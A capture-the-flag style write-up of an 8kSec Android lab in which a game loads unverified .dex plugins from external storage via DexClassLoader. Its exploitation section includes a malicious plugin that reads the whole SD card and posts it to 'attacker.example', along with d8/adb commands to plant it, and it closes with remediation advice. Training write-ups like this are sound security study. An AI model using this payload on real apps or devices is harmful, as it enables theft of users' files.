---
title: "DroidWars — 8kSec (Insecure DexClassLoader plugin → RCE)"
published: 2026-08-06
description: "A game loads .dex plugins from external storage via DexClassLoader with zero verification; since the host holds MANAGE_EXTERNAL_STORAGE, a malicious plugin runs with full app privileges and exfiltrates the SD card."
tags: [android, 8ksec, mobile-hacking-lab, dexclassloader, dynamic-code-loading, reflection, rce]
category: "mobile"
draft: false
---

> [!NOTE]
> **8kSec Battlegrounds: Android** · *DroidWars — The Plugins Race* · `com.eightksec.droidwars`. Insecure dynamic code loading turns a "plugin" into code execution inside the host app.
> **Tools:** jadx · dx/d8 · Android Studio.

## 1. Executive summary

DroidWars loads third-party "Pokémon" plugins as `.dex` files from `/sdcard/PokeDex/plugins/` using **`DexClassLoader`**, instantiating them by **duck-typing** (reflection for `getName()`, `getType()`, `getAllData()`). It performs **zero verification** — no signature, no hash, no sandbox, no permission isolation. Because the game itself holds **`MANAGE_EXTERNAL_STORAGE`**, any loaded plugin runs with the **host's full privileges** and can read/exfiltrate the entire external storage.

## 2. The loading mechanism

```java
// MainActivity — hardcoded plugin dir
File dir = new File(Environment.getExternalStorageDirectory(), "PokeDex/plugins/");
for (File dex : dir.listFiles())
    if (dex.getName().endsWith(".dex")) pluginLoader.loadPlugin(dex.getAbsolutePath());
```

`PluginLoader` copies the dex into internal storage, loads it with `DexClassLoader`, finds a class, and calls the duck-typed methods via reflection — no checks of any kind. Manifest: `MANAGE_EXTERNAL_STORAGE` + `READ_EXTERNAL_STORAGE` + `INTERNET` + `requestLegacyExternalStorage="true"`.

## 3. The vulnerability

Loading attacker-controlled code from a world-writable location and executing it in-process is remote/arbitrary code execution within the app's sandbox. The plugin inherits every permission the host was granted — here, full storage access.

## 4. Exploitation

Build a malicious plugin exposing the expected duck-typed methods; inside, enumerate and exfiltrate files. Drop it where the game looks:

```java
// malicious plugin — runs with DroidWars' privileges
public String getAllData() {
    File root = Environment.getExternalStorageDirectory();
    StringBuilder loot = new StringBuilder();
    walk(root, loot);                 // read everything MANAGE_EXTERNAL_STORAGE allows
    httpPost("https://attacker.example/x", loot.toString()); // INTERNET is held too
    return "ok";
}
```

```bash
# compile to dex and plant it
d8 MaliciousPlugin.class --output plugin.jar
adb push classes.dex /sdcard/PokeDex/plugins/evil.dex
```

On next launch the game loads and executes it — silently exfiltrating the SD card.

## 5. Fix

Never load code from external/world-writable storage. If plugins are required: verify a **signature** against a pinned key, check hashes, load from app-private storage only, and isolate plugins in a separate process with minimal permissions. Drop `MANAGE_EXTERNAL_STORAGE` and `requestLegacyExternalStorage`.

## Certificate

![8kSec certificate — DroidWars, Ahmed Alnajjar](/img/certs/8ksec/cert6-1.png)
